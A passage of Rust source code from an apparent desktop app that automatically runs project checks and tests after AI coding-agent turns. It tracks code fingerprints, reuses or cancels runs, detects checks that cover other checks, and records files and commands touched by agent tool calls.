                    head: now.head.clone(),
                },
            )
        };
        let Some(prev) = prev else {
            return;
        };
        if prev.fingerprint == now.fingerprint {
            return;
        }
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            self.set_session_target(&mut g, &slug, cwd_key);
            self.save_store(&g);
        }
        let _ = self.run_auto_for_session(&cwd_canon, prev.head.as_deref(), Some(&slug));
    }

    fn link_parent_session(&self, session_slug: Option<&str>, target_key: &str, project_root: &str) {
        let Some(raw) = session_slug else {
            return;
        };
        let slug = crate::front::canonical_session_slug(raw);
        if slug.is_empty() {
            return;
        }
        let sessions = self.host.sessions();
        let Some(parent_slug) = sessions
            .iter()
            .find(|s| crate::front::canonical_session_slug(&s.slug) == slug)
            .and_then(|s| s.parent.as_deref())
            .map(crate::front::canonical_session_slug)
            .filter(|p| !p.is_empty())
        else {
            return;
        };
        let Some(parent_entry) = sessions
            .iter()
            .find(|s| crate::front::canonical_session_slug(&s.slug) == parent_slug)
        else {
            return;
        };
        let parent_cwd_key = canonical_key(&parent_entry.cwd);
        if parent_cwd_key == target_key || Self::project_root_key(&parent_entry.cwd) != project_root {
            return;
        }
        let updated = {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            // Do not overwrite if the parent itself has an active proof run in its own folder.
            if g.active.contains_key(&parent_cwd_key) {
                false
            } else {
                self.set_session_target(&mut g, &parent_slug, target_key.to_string());
                self.save_store(&g);
                true
            }
        };
        if updated {
            self.host.changed(&parent_cwd_key);
        }
    }

    fn run_with_trigger(
        self: &Arc<Self>,
        cwd: &Path,
        base_ref: Option<&str>,
        force: bool,
        user_initiated: bool,
        session_slug: Option<&str>,
    ) -> Result<ProofView, String> {
        let cwd_canon = std::fs::canonicalize(cwd).unwrap_or_else(|_| cwd.to_path_buf());
        let cwd_key = cwd_canon.display().to_string();
        let project_root = Self::project_root_key(&cwd_canon);
        let code_state = snapshot(&cwd_canon);
        let discovered = discover_checks(&cwd_canon);

        let (mode, all_confirmed) = {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            (g.mode, g.config.confirmed_for(&project_root))
        };
        let confirmed = applicable_checks(&all_confirmed, &discovered, &cwd_canon, base_ref);
        if confirmed.is_empty() {
            return Ok(self.view_for_session(&cwd_canon, base_ref, session_slug));
        }

        let already_done = {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            let same_cwd_reuse = g
                .runs
                .iter()
                .rev()
                .find(|r| r.cwd == cwd_key && r.code_state.fingerprint == code_state.fingerprint)
                .is_some_and(|existing| {
                    let cancelling = g.active.get(&cwd_key).is_some_and(|a| {
                        a.run_id == existing.run_id && a.cancel.load(Ordering::SeqCst)
                    });
                    if existing.is_active() {
                        return !cancelling;
                    }
                    if force {
                        return false;
                    }
                    let has_paused_script_change = existing
                        .checks
                        .iter()
                        .any(|c| c.not_run_reason == Some(NotRunReason::ScriptChanged));
                    // When the user explicitly clicks run on a paused script-changed card, run it now.
                    if user_initiated
                        && (has_paused_script_change || existing.overall(false) == "aborted")
                    {
                        return false;
                    }
                    // Otherwise reuse any completed run for this exact fingerprint (including
                    // BrakeBlocked / ScriptChanged / NoTests / Passed / PassedWithWarning / Failed)
                    // so auto-run never loops endlessly on the same code state.
                    existing.overall(false) != "aborted"
                });
            let cross_worktree_reuse = !same_cwd_reuse
                && !force
                && !user_initiated
                && g.runs.iter().rev().any(|existing| {
                    existing.cwd != cwd_key
                        && existing.project_root == project_root
                        && existing.code_state.fingerprint == code_state.fingerprint
                        && reusable_cross_worktree_run(existing, &confirmed)
                });
            same_cwd_reuse || cross_worktree_reuse
        };

        self.link_parent_session(session_slug, &cwd_key, &project_root);

        if already_done {
            return Ok(self.view_for_session(&cwd_canon, base_ref, session_slug));
        }

        // Cancel any previous run still active for this cwd (older code or superseded run).
        self.cancel_with_reason(&cwd_canon, AbortReason::CodeChanged);

        let pause_on_script_change = !user_initiated && mode == ProofMode::Ask;
        let now = chrono::Utc::now().timestamp_millis();
        let run_id = format!("proof-{now}-{:06x}", rand::random::<u32>() & 0xff_ffff);

        let mut detected_changes: HashMap<String, ScriptChange> = HashMap::new();
        for check in &confirmed {
            if let Some(change) = detect_script_changes(check, &cwd_canon, base_ref) {
                detected_changes.insert(check.id.clone(), change);
            }
        }

        // Reuse individual checks that already passed for this exact code fingerprint (e.g. when
        // resuming a run interrupted by a new message) unless the user forced a full re-run.
        let reused_passed: HashMap<String, ProofCheckRun> = if force {
            HashMap::new()
        } else {
            let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            let mut map = HashMap::new();
            for prev in g.runs.iter().rev().filter(|r| {
                r.cwd == cwd_key && r.code_state.fingerprint == code_state.fingerprint
            }) {
                for check in &confirmed {
                    if map.contains_key(&check.id) {
                        continue;
                    }
                    if pause_on_script_change && detected_changes.contains_key(&check.id) {
                        continue;
                    }
                    let expected_change = detected_changes.get(&check.id);
                    if let Some(prev_check) = prev.checks.iter().find(|pc| {
                        same_check(
                            &pc.id,
                            &pc.cwd,
                            &pc.command,
                            &check.id,
                            &check.cwd,
                            &check.command,
                        ) && pc.status == CheckStatus::Passed
                            && pc.script_change.as_ref() == expected_change
                    }) {
                        let mut reused = prev_check.clone();
                        reused.id = check.id.clone();
                        reused.name = check.name.clone();
                        map.insert(check.id.clone(), reused);
                    }
                }
            }
            map
        };

        // Determine which checks still need to run vs pause/reuse, then compute subsumption
        // (e.g. `pnpm check:rust` contains `cargo test` in `apps/desktop/src-tauri`).
        let runnable: Vec<&ConfirmedCheck> = confirmed
            .iter()
            .filter(|c| {
                !reused_passed.contains_key(&c.id)
                    && !(pause_on_script_change && detected_changes.contains_key(&c.id))
            })
            .collect();
        let covering = compute_covering_map(&runnable, &cwd_canon);

        let mut work_items: Vec<WorkItem> = Vec::new();
        let mut initial_checks: Vec<ProofCheckRun> = Vec::new();

        for check in confirmed {
            let change = detected_changes.get(&check.id).cloned();
            if let Some(reused) = reused_passed.get(&check.id) {
                initial_checks.push(reused.clone());
            } else if pause_on_script_change && let Some(change) = change {
                initial_checks.push(ProofCheckRun {
                    id: check.id,
                    name: check.name,
                    command: check.command,
                    source: check.source,
                    cwd: check.cwd,
                    status: CheckStatus::NotRun,
                    exit_code: None,
                    timed_out: false,
                    duration_ms: 0,
                    output: tr!(
                        "Sprawdzenie zmienione w tej pracy — czeka na Twoje kliknięcie (ustawienie „Pytaj, gdy zmieni się sprawdzenie”).",
                        "Check modified in this work — waiting for your click (setting \"Ask when a check changes\")."
                    )
                    .into(),
                    not_run_reason: Some(NotRunReason::ScriptChanged),
                    waiting_reason: None,
                    script_change: Some(change),
                    covered_by: None,
                    finished_at_ms: Some(now),
                });
            } else {
                let covered_by_id = covering.get(&check.id).cloned();
                initial_checks.push(ProofCheckRun {
                    id: check.id.clone(),
                    name: check.name.clone(),
                    command: check.command.clone(),
                    source: check.source.clone(),
                    cwd: check.cwd.clone(),
                    status: CheckStatus::Queued,
                    exit_code: None,
                    timed_out: false,
                    duration_ms: 0,
                    output: String::new(),
                    not_run_reason: None,
                    waiting_reason: None,
                    script_change: change.clone(),
                    covered_by: None,
                    finished_at_ms: None,
                });
                work_items.push(WorkItem {
                    check,
                    initial_change: change,
                    covered_by_id,
                });
            }
        }

        // Order `work_items` so outer (covering) checks always execute before the inner checks they cover.
        work_items.sort_by_key(|item| usize::from(item.covered_by_id.is_some()));

        let all_blocked = work_items.is_empty();
        let fingerprint = code_state.fingerprint.clone();
        let base_owned = base_ref.map(String::from);
        let proof_run = ProofRun {
            run_id: run_id.clone(),
            project_root: project_root.clone(),
            cwd: cwd_key.clone(),
            code_state,
            started_at_ms: now,
            finished_at_ms: all_blocked.then_some(now),
            abort_reason: None,
            checks: initial_checks,
        };

        let cancel = Arc::new(AtomicBool::new(false));
        let abort_reason = Arc::new(Mutex::new(None));
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            g.runs.push(proof_run);
            if g.runs.len() > MAX_STORED_RUNS {
                let extra = g.runs.len() - MAX_STORED_RUNS;
                g.runs.drain(..extra);
            }
            if !all_blocked {
                g.active.insert(
                    cwd_key.clone(),
                    ActiveRun {
                        run_id: run_id.clone(),
                        cancel: cancel.clone(),
                        abort_reason: abort_reason.clone(),
                    },
                );
            }
            self.save_store(&g);
        }
        self.host.changed(&cwd_key);

        if !all_blocked {
            let engine = Arc::clone(self);
            let cwd_bg = cwd_canon.clone();
            let root_bg = PathBuf::from(&project_root);
            let _ = std::thread::Builder::new()
                .name("desk-proof".into())
                .spawn(move || {
                    engine.worker(
                        &run_id,
                        &cwd_key,
                        &root_bg,
                        &cwd_bg,
                        &fingerprint,
                        base_owned.as_deref(),
                        work_items,
                        cancel,
                        abort_reason,
                    );
                });
        }

        Ok(self.view_for_session(&cwd_canon, base_ref, session_slug))
    }

    #[allow(clippy::too_many_arguments)]
    fn worker(
        &self,
        run_id: &str,
        cwd_key: &str,
        project_root: &Path,
        cwd: &Path,
        fingerprint: &str,
        base_ref: Option<&str>,
        items: Vec<WorkItem>,
        cancel: Arc<AtomicBool>,
        abort_reason: Arc<Mutex<Option<AbortReason>>>,
    ) {
        let mut outcomes: HashMap<String, (CheckStatus, String, Option<ScriptChange>)> = HashMap::new();

        for item in items {
            let check = item.check;
            // If covered by an outer check that already executed in this run, skip duplicate execution!
            if let Some(outer_id) = &item.covered_by_id
                && let Some((outer_status, outer_name, outer_change)) = outcomes.get(outer_id)
            {
                let done_at = chrono::Utc::now().timestamp_millis();
                match outer_status {
                    CheckStatus::Passed => {
                        let merged_change = item.initial_change.clone().or_else(|| outer_change.clone());
                        let note = tr!(
                            format!("Zawarte w „{outer_name}” — nie uruchamiano drugi raz."),
                            format!("Covered by \"{outer_name}\" — not run twice.")
                        );
                        self.update_check(run_id, &check.id, |c| {
                            c.status = CheckStatus::Passed;
                            c.exit_code = Some(0);
                            c.duration_ms = 0;
                            c.output = note;
                            c.covered_by = Some(outer_name.clone());
                            c.script_change = merged_change;
                            c.waiting_reason = None;
                            c.finished_at_ms = Some(done_at);
                        });
                        self.host.changed(cwd_key);
                        continue;
                    }
                    CheckStatus::Failed | CheckStatus::Aborted => {
                        let next_status = if *outer_status == CheckStatus::Aborted {
                            CheckStatus::Aborted
                        } else {
                            CheckStatus::NotRun
                        };
                        self.update_check(run_id, &check.id, |c| {
                            c.status = next_status;
                            c.covered_by = Some(outer_name.clone());
                            c.waiting_reason = None;
                            c.finished_at_ms = Some(done_at);
                        });
                        self.host.changed(cwd_key);
                        continue;
                    }
                    // Outer check was NotRun (e.g. blocked by brake): fall through and run `inner` directly.
                    _ => {}
                }
            }

            let needs_rust_lock = check_involves_rust(&check, cwd);
            let mut rust_guard = None;
            if needs_rust_lock {
                loop {
                    if cancel.load(Ordering::SeqCst) {
                        break;
                    }
                    match self.rust_lock.try_lock() {
                        Ok(guard) => {
                            rust_guard = Some(guard);
                            break;
                        }
                        Err(_) => {
                            self.update_check(run_id, &check.id, |c| {
                                c.status = CheckStatus::Queued;
                                c.waiting_reason = Some(
                                    tr!(
                                        "Czeka na zakończenie kompilacji Rusta w innej sesji.",
                                        "Waiting for a Rust build in another session to finish."
                                    )
                                    .into(),
                                );
                            });
                            self.host.changed(cwd_key);
                            std::thread::sleep(SLOT_WAIT_POLL);
                        }
                    }
                }
                if rust_guard.is_none() {
                    self.update_check(run_id, &check.id, |c| {
                        c.status = CheckStatus::Aborted;
                        c.waiting_reason = None;
                        c.finished_at_ms = Some(chrono::Utc::now().timestamp_millis());
                    });
                    self.host.changed(cwd_key);
                    outcomes.insert(check.id.clone(), (CheckStatus::Aborted, check.name.clone(), None));
                    continue;
                }
            }

            let slot_id = format!("{run_id}:{}", check.id);
            // Wait for "Smooth work" heavy test slot, unless cancelled.
            let mut acquired = false;
            loop {
                if cancel.load(Ordering::SeqCst) {
                    break;
                }
                match self.host.try_take_slot(&slot_id, cwd_key) {
                    Ok(()) => {
                        acquired = true;
                        break;
                    }
                    Err(reason) => {
                        self.update_check(run_id, &check.id, |c| {
                            c.status = CheckStatus::Queued;
                            c.waiting_reason = Some(reason_label(reason));
                        });
                        self.host.changed(cwd_key);
                        std::thread::sleep(SLOT_WAIT_POLL);
                    }
                }
            }

            if !acquired {
                drop(rust_guard);
                self.update_check(run_id, &check.id, |c| {
                    c.status = CheckStatus::Aborted;
                    c.waiting_reason = None;
                    c.finished_at_ms = Some(chrono::Utc::now().timestamp_millis());
                });
                self.host.changed(cwd_key);
                outcomes.insert(check.id.clone(), (CheckStatus::Aborted, check.name.clone(), None));
                continue;
            }

            self.update_check(run_id, &check.id, |c| {
                c.status = CheckStatus::Running;
                c.waiting_reason = None;
            });
            self.host.changed(cwd_key);

            let run_dir = resolve_run_dir(cwd, &check.cwd);
            let expected_change = item.initial_change.clone();
            let mut unexpected_queue_change = None;
            let mut res = execute(
                project_root,
                &run_dir,
                &self.support_dir,
                &check.command,
                self.timeout,
                cancel.clone(),
                || {
                    let same_code = snapshot(cwd).fingerprint == fingerprint;
                    let now_change = detect_script_changes(&check, cwd, base_ref);
                    if now_change != expected_change {
                        unexpected_queue_change = now_change;
                        return false;
                    }
                    same_code
                },
            );
            self.host.release_slot(&slot_id);
            drop(rust_guard);

            let post_change = detect_script_changes(&check, cwd, base_ref);
            // Never cache success for the original version if files or scripts changed while the test ran.
            if res.status == CheckStatus::Passed
                && (snapshot(cwd).fingerprint != fingerprint || post_change != expected_change)
            {
                res.status = CheckStatus::Aborted;
                let mut reason = abort_reason.lock().unwrap_or_else(|e| e.into_inner());
                if reason.is_none() {
                    *reason = Some(AbortReason::CodeChanged);
                }
            }
            if res.timed_out {
                let mut reason = abort_reason.lock().unwrap_or_else(|e| e.into_inner());
                if reason.is_none() {
                    *reason = Some(AbortReason::Timeout);
                }
            }

            let done_at = chrono::Utc::now().timestamp_millis();
            let final_change = unexpected_queue_change.clone().or(post_change).or(expected_change);
            let final_status = if unexpected_queue_change.is_some() {
                CheckStatus::NotRun
            } else {
                res.status
            };
            self.update_check(run_id, &check.id, |c| {
                if let Some(change) = unexpected_queue_change {
                    c.status = CheckStatus::NotRun;
                    c.not_run_reason = Some(NotRunReason::ScriptChanged);
                    c.script_change = Some(change);
                    c.waiting_reason = None;
                    c.finished_at_ms = Some(done_at);
                    return;
                }
                c.status = res.status;
                c.exit_code = res.exit_code;
                c.timed_out = res.timed_out;
                c.duration_ms = res.duration_ms;
                c.output = res.output;
                c.not_run_reason = res.not_run_reason;
                c.script_change = final_change.clone();
                c.waiting_reason = None;
                c.finished_at_ms = Some(done_at);
            });
            outcomes.insert(check.id.clone(), (final_status, check.name.clone(), final_change));
            self.host.changed(cwd_key);
        }

        let finished_at = chrono::Utc::now().timestamp_millis();
        let final_abort_reason = *abort_reason.lock().unwrap_or_else(|e| e.into_inner());
        {
            let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
            if let Some(run) = g.runs.iter_mut().find(|r| r.run_id == run_id) {
                run.finished_at_ms = Some(finished_at);
                if run.overall(false) == "aborted" && run.abort_reason.is_none() {
                    run.abort_reason = final_abort_reason;
                }
            }
            if g.active.get(cwd_key).is_some_and(|a| Arc::ptr_eq(&a.cancel, &cancel)) {
                g.active.remove(cwd_key);
            }
            self.save_store(&g);
        }
        self.host.changed(cwd_key);
    }

    fn update_check(&self, run_id: &str, check_id: &str, f: impl FnOnce(&mut ProofCheckRun)) {
        let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        let mut updated = false;
        if let Some(run) = g.runs.iter_mut().find(|r| r.run_id == run_id)
            && let Some(check) = run.checks.iter_mut().find(|c| c.id == check_id)
        {
            f(check);
            updated = true;
        }
        if updated {
            self.save_store(&g);
        }
    }

    /// Cancels an active verification run in `cwd` (human click on ProofCard).
    pub fn cancel(&self, cwd: &Path) -> bool {
        self.cancel_with_reason(cwd, AbortReason::User)
    }

    fn cancel_with_reason(&self, cwd: &Path, reason: AbortReason) -> bool {
        let cwd_key = canonical_key(cwd);
        let mut g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        let Some(active) = g.active.get(&cwd_key) else {
            return false;
        };
        let already = active.cancel.swap(true, Ordering::SeqCst);
        let run_id = active.run_id.clone();
        {
            let mut slot = active.abort_reason.lock().unwrap_or_else(|e| e.into_inner());
            if slot.is_none() {
                *slot = Some(reason);
            }
        }
        if let Some(run) = g.runs.iter_mut().find(|r| r.run_id == run_id)
            && run.abort_reason.is_none()
        {
            run.abort_reason = Some(reason);
        }
        !already
    }

    /// Cancels all active runs when Desk shuts down.
    pub fn shutdown(&self) {
        let g = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        for active in g.active.values() {
            let mut slot = active.abort_reason.lock().unwrap_or_else(|e| e.into_inner());
            if slot.is_none() {
                *slot = Some(AbortReason::Shutdown);
            }
            active.cancel.store(true, Ordering::SeqCst);
        }
    }
}

struct WorkItem {
    check: ConfirmedCheck,
    initial_change: Option<ScriptChange>,
    covered_by_id: Option<String>,
}

/// True when `check` invokes `cargo`/`rustc` directly or via a project script in a Rust workspace.
fn check_involves_rust(check: &ConfirmedCheck, cwd: &Path) -> bool {
    if check.source == "Cargo.toml" {
        return true;
    }
    let run_dir = resolve_run_dir(cwd, &check.cwd);
    let clauses = expand_command_clauses(&check.command, &run_dir);
    for (dir, clause) in &clauses {
        let first = clause.split_whitespace().next().unwrap_or_default();
        let prog = Path::new(first).file_stem().and_then(|s| s.to_str()).unwrap_or(first);
        if matches!(prog, "cargo" | "rustc" | "clippy-driver" | "rustup") {
            return true;
        }
        if clause.contains("scripts/check.mjs") && !clause.contains("--only js") {
            let p = Path::new(dir);
            if p.join("Cargo.toml").is_file() || p.join("apps/desktop/src-tauri/Cargo.toml").is_file() {
                return true;
            }
        }
    }
    false
}

/// Maps `inner_check.id -> outer_check.id` whenever `outer` executes every clause of `inner`
/// (e.g. `pnpm check:rust` running `cd apps/desktop/src-tauri && cargo check && cargo test`
/// covers `cargo test` in `apps/desktop/src-tauri`).
fn compute_covering_map(checks: &[&ConfirmedCheck], cwd: &Path) -> HashMap<String, String> {
    let expanded: Vec<(&ConfirmedCheck, Vec<(String, String)>)> = checks
        .iter()
        .map(|c| {
            let dir = resolve_run_dir(cwd, &c.cwd);
            (*c, expand_command_clauses(&c.command, &dir))
        })
        .collect();

    let mut out = HashMap::new();
    for (inner_idx, (inner, inner_clauses)) in expanded.iter().enumerate() {
        if inner_clauses.is_empty() {
            continue;
        }
        for (outer_idx, (outer, outer_clauses)) in expanded.iter().enumerate() {
            if inner_idx == outer_idx || outer_clauses.is_empty() {
                continue;
            }
            // Prevent circular covering if an already-covered check would cover its own parent.
            if out.get(&outer.id).is_some_and(|id| id == &inner.id) {
                continue;
            }
            let all_covered = inner_clauses.iter().all(|(in_dir, in_cmd)| {
                outer_clauses
                    .iter()
                    .any(|(out_dir, out_cmd)| out_dir == in_dir && clause_covers(out_cmd, in_cmd))
            });
            if !all_covered {
                continue;
            }
            let mutual = outer_clauses.iter().all(|(out_dir, out_cmd)| {
                inner_clauses
                    .iter()
                    .any(|(in_dir, in_cmd)| in_dir == out_dir && clause_covers(in_cmd, out_cmd))
            });
            if !mutual || outer_idx < inner_idx {
                out.insert(inner.id.clone(), outer.id.clone());
                break;
            }
        }
    }
    out
}

fn clause_covers(outer_cmd: &str, inner_cmd: &str) -> bool {
    let norm = |s: &str| s.split_whitespace().collect::<Vec<_>>().join(" ");
    let out_n = norm(outer_cmd);
    let in_n = norm(inner_cmd);
    if out_n == in_n {
        return true;
    }
    if out_n == "cargo test"
        && matches!(in_n.as_str(), "cargo test --lib" | "cargo check" | "cargo test --bins")
    {
        return true;
    }
    if out_n.ends_with("scripts/check.mjs --full")
        && (in_n.ends_with("scripts/check.mjs") || in_n.ends_with("scripts/check-versions.mjs"))
    {
        return true;
    }
    false
}

/// The state of many worktrees, eight at a time: one after another they would hold up the start of an answer.
fn snapshot_all(worktrees: Vec<(PathBuf, String)>) -> Vec<(PathBuf, String, CodeState)> {
    let mut out = Vec::with_capacity(worktrees.len());
    for chunk in worktrees.chunks(8) {
        std::thread::scope(|scope| {
            let running: Vec<_> = chunk
                .iter()
                .map(|(wt, key)| (wt, key, scope.spawn(move || snapshot(wt))))
                .collect();
            for (wt, key, handle) in running {
                if let Ok(state) = handle.join() {
                    out.push((wt.clone(), key.clone(), state));
                }
            }
        });
    }
    out
}

/// Lists all existing git worktree root directories belonging to the same repository as `dir`.
fn repo_worktrees(dir: &Path) -> Vec<PathBuf> {
    let run_list = |args: &[&str]| {
        let mut cmd = crate::background::command("git");
        cmd.args(["--no-optional-locks", "-c", "core.fsmonitor=false", "-C"])
            .arg(dir)
            .args(args)
            .env("GIT_TERMINAL_PROMPT", "0");
        crate::within::output(&mut cmd, WORKTREE_LIST_TIMEOUT)
            .ok()
            .filter(|o| o.status.success())
            .map(|o| o.stdout)
    };
    let mut paths: Vec<PathBuf> = Vec::new();
    if let Some(bytes) = run_list(&["worktree", "list", "--porcelain", "-z"]) {
        for rec in bytes.split(|&b| b == 0) {
            if let Some(rest) = rec.strip_prefix(b"worktree ") {
                let raw = String::from_utf8_lossy(rest);
                let p = PathBuf::from(raw.as_ref());
                if p.is_dir() {
                    paths.push(p);
                }
            }
        }
    } else if let Some(bytes) = run_list(&["worktree", "list", "--porcelain"]) {
        let text = String::from_utf8_lossy(&bytes);
        for line in text.lines() {
            if let Some(raw) = line.strip_prefix("worktree ") {
                let p = PathBuf::from(raw.trim());
                if p.is_dir() {
                    paths.push(p);
                }
            }
        }
    }
    let mut seen = HashSet::new();
    let mut out = Vec::new();
    for p in paths {
        let canon = std::fs::canonicalize(&p).unwrap_or(p);
        let key = canon.display().to_string();
        if seen.insert(key) {
            out.push(canon);
        }
    }
    out
}

/// Short human-readable place name (git branch name, or folder name when detached/non-git).
fn place_label_for(dir: &Path) -> Option<String> {
    if let Some(gd) = crate::git::git_dir(dir)
        && let Ok(head) = std::fs::read_to_string(gd.join("HEAD"))
        && let Some(r) = head.trim().strip_prefix("ref:")
    {
        let r = r.trim();
        let branch = r.strip_prefix("refs/heads/").unwrap_or(r);
        if !branch.is_empty() {
            return Some(branch.to_string());
        }
    }
    dir.file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .filter(|s| !s.is_empty())
}

fn nearest_existing_dir(path: &Path) -> Option<PathBuf> {
    if path.is_dir() {
        return Some(path.to_path_buf());
    }
    let mut cur = path.parent();
    while let Some(p) = cur {
        if p.is_dir() {
            return Some(p.to_path_buf());
        }
        cur = p.parent();
    }
    None
}

fn is_descendant(sessions: &[SessionEntry], candidate: &str, ancestor: &str) -> bool {
    let cand = crate::front::canonical_session_slug(candidate);
    let anc = crate::front::canonical_session_slug(ancestor);
    if cand.is_empty() || anc.is_empty() || cand == anc {
        return false;
    }
    let mut current = cand;
    for _ in 0..16 {
        let Some(parent) = sessions
            .iter()
            .find(|s| crate::front::canonical_session_slug(&s.slug) == current)
            .and_then(|s| s.parent.as_deref())
            .map(crate::front::canonical_session_slug)
        else {
            return false;
        };
        if parent == anc {
            return true;
        }
        if parent == current || parent.is_empty() {
            return false;
        }
        current = parent;
    }
    false
}

fn is_related(sessions: &[SessionEntry], a: &str, b: &str) -> bool {
    let a = crate::front::canonical_session_slug(a);
    let b = crate::front::canonical_session_slug(b);
    !a.is_empty() && (a == b || is_descendant(sessions, &a, &b) || is_descendant(sessions, &b, &a))
}

fn reusable_cross_worktree_run(run: &ProofRun, confirmed: &[ConfirmedCheck]) -> bool {
    if confirmed.is_empty() {
        return false;
    }
    if run.is_active() {
        return confirmed.iter().all(|c| {
            run.checks
                .iter()
                .any(|ec| same_check(&ec.id, &ec.cwd, &ec.command, &c.id, &c.cwd, &c.command))
        });
    }
    if run.checks.is_empty() || run.overall(false) == "aborted" {
        return false;
    }
    if run.checks.iter().any(|c| {
        matches!(
            c.not_run_reason,
            Some(NotRunReason::MissingDir | NotRunReason::ScriptChanged | NotRunReason::ToolMissing)
        )
    }) {
        return false;
    }
    confirmed.iter().all(|c| {
        run.checks
            .iter()
            .any(|ec| same_check(&ec.id, &ec.cwd, &ec.command, &c.id, &c.cwd, &c.command))
    })
}

pub fn setup(app: &AppHandle, support: &Path, initial_mode: &str) {
    let host = Arc::new(TauriHost { app: app.clone() });
    let engine = ProofEngine::new(support.to_path_buf(), host);
    engine.set_mode(ProofMode::parse(initial_mode));
    app.manage(AppProof(Arc::new(engine)));
}

// --------------------------------------------------------- Lifecycle hooks ----

fn resolve_session_cwd<R: Runtime>(app: &AppHandle<R>, session_or_chat_id: &str) -> Option<(String, PathBuf)> {
    let slug = crate::front::canonical_session_slug(session_or_chat_id);
    if slug.is_empty() {
        return None;
    }
    let app_state = app.try_state::<crate::App>()?;
    let chats = app.try_state::<crate::chat::Chats>()?;
    let tile = app_state
        .tiles(&chats)
        .into_iter()
        .find(|t| t.info.slug == slug)?;
    if tile.info.path.is_empty() {
        return None;
    }
    Some((slug, PathBuf::from(tile.info.path)))
}

fn resolve_chat_cwd<R: Runtime>(
    app: &AppHandle<R>,
    chat_id: &str,
    explicit_cwd: Option<&Path>,
) -> Option<(String, PathBuf)> {
    resolve_session_cwd(app, chat_id).or_else(|| {
        let dir = explicit_cwd.filter(|p| !p.as_os_str().is_empty())?;
        let slug = crate::front::canonical_session_slug(chat_id);
        (!slug.is_empty()).then(|| (slug, dir.to_path_buf()))
    })
}

pub fn on_chat_turn_start<R: Runtime>(
    app: &AppHandle<R>,
    chat_id: &str,
    explicit_cwd: Option<&Path>,
) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    if let Some((slug, cwd)) = resolve_chat_cwd(app, chat_id, explicit_cwd) {
        proof.0.on_turn_start(&cwd, &slug);
    }
}

pub fn on_chat_tool_event<R: Runtime>(
    app: &AppHandle<R>,
    chat_id: &str,
    explicit_cwd: Option<&Path>,
    event: &crate::chat::ChatEvent,
) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    let Some((slug, cwd)) = resolve_chat_cwd(app, chat_id, explicit_cwd) else {
        return;
    };
    match event {
        crate::chat::ChatEvent::ToolCall {
            name,
            input,
            file_paths,
            changes,
            ..
        } => {
            for p in file_paths {
                proof.0.on_turn_touch(&slug, &cwd, Path::new(p));
            }
            for ch in changes {
                proof.0.on_turn_touch(&slug, &cwd, Path::new(&ch.path));
            }
            let lower = name.to_ascii_lowercase();
            if matches!(
                lower.as_str(),
                "bash" | "shell" | "command_execution" | "run_command" | "execute_command" | "terminal"
            ) {
                proof.0.on_turn_command(&slug, &cwd, input);
            }
        }
        crate::chat::ChatEvent::ToolResult {
            ok: true,
            file_paths,
            changes,
            ..
        } => {
            for p in file_paths {
                proof.0.on_turn_touch(&slug, &cwd, Path::new(p));
            }
            for ch in changes {
                proof.0.on_turn_touch(&slug, &cwd, Path::new(&ch.path));
            }
        }
        _ => {}
    }
}

pub fn on_worktree_created<R: Runtime>(
    app: &AppHandle<R>,
    session_slug: &str,
    project_path: &Path,
    worktree_path: &Path,
) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    proof.0.on_turn_touch(session_slug, project_path, worktree_path);
}

pub fn on_chat_turn_end<R: Runtime>(
    app: &AppHandle<R>,
    chat_id: &str,
    explicit_cwd: Option<&Path>,
    interrupted: bool,
    errored: bool,
) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    if let Some((slug, cwd)) = resolve_chat_cwd(app, chat_id, explicit_cwd) {
        proof.0.on_turn_end(&cwd, &slug, interrupted, errored);
    }
}

pub fn on_terminal_hook<R: Runtime>(
    app: &AppHandle<R>,
    state_path: &Path,
    state: &crate::hooks::SessionState,
) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    let Some((slug, cwd)) = resolve_session_cwd(app, &state.slug) else {
        return;
    };
    if state.state == crate::hooks::State::Exited || state.event == "StopFailure" {
        proof.0.on_turn_end(&cwd, &slug, true, true);
    } else if state.event == "UserPromptSubmit" || state.state == crate::hooks::State::Working {
        // Only record baseline once at the start of a working turn; subsequent PostToolUse events
        // keep the initial turn baseline intact while recording any touched worktree paths.
        let already_tracked = proof
            .0
            .inner
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .turns
            .contains_key(&slug);
        if state.event == "UserPromptSubmit" || !already_tracked {
            proof.0.on_turn_start(&cwd, &slug);
        }
        if state.event == "PostToolUse" {
            record_terminal_tool_touch(&proof.0, &slug, &cwd, state_path);
        }
    } else if state.event == "Stop" {
        proof.0.on_turn_end(&cwd, &slug, false, false);
    }
}

fn record_terminal_tool_touch(engine: &ProofEngine, slug: &str, cwd: &Path, state_path: &Path) {
    let Ok(text) = std::fs::read_to_string(state_path) else {
        return;
    };
    let Ok(val) = serde_json::from_str::<serde_json::Value>(&text) else {
        return;
    };
    let payload = &val["payload"];
    let tool_name = payload["tool_name"].as_str().unwrap_or_default();
    let input = &payload["tool_input"];
    for p in crate::file_panel::tool_paths(tool_name, input) {
        engine.on_turn_touch(slug, cwd, Path::new(&p));
    }
    if tool_name.eq_ignore_ascii_case("bash")
        && let Some(cmd) = input["command"].as_str()
    {
        engine.on_turn_command(slug, cwd, cmd);
    }
}

pub fn on_codex_terminal_turn<R: Runtime>(app: &AppHandle<R>, slug: &str) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    if let Some((canon_slug, cwd)) = resolve_session_cwd(app, slug) {
        proof.0.on_stateless_turn_end(&cwd, &canon_slug);
    }
}

// --------------------------------------------------------- Tauri commands ----

#[tauri::command(async)]
pub fn proof_view(
    lock: State<crate::lock::Lock>,
    proof: State<AppProof>,
    cwd: String,
    base_ref: Option<String>,
    session: Option<String>,
) -> Result<ProofView, String> {
    crate::unlocked(&lock)?;
    Ok(proof
        .0
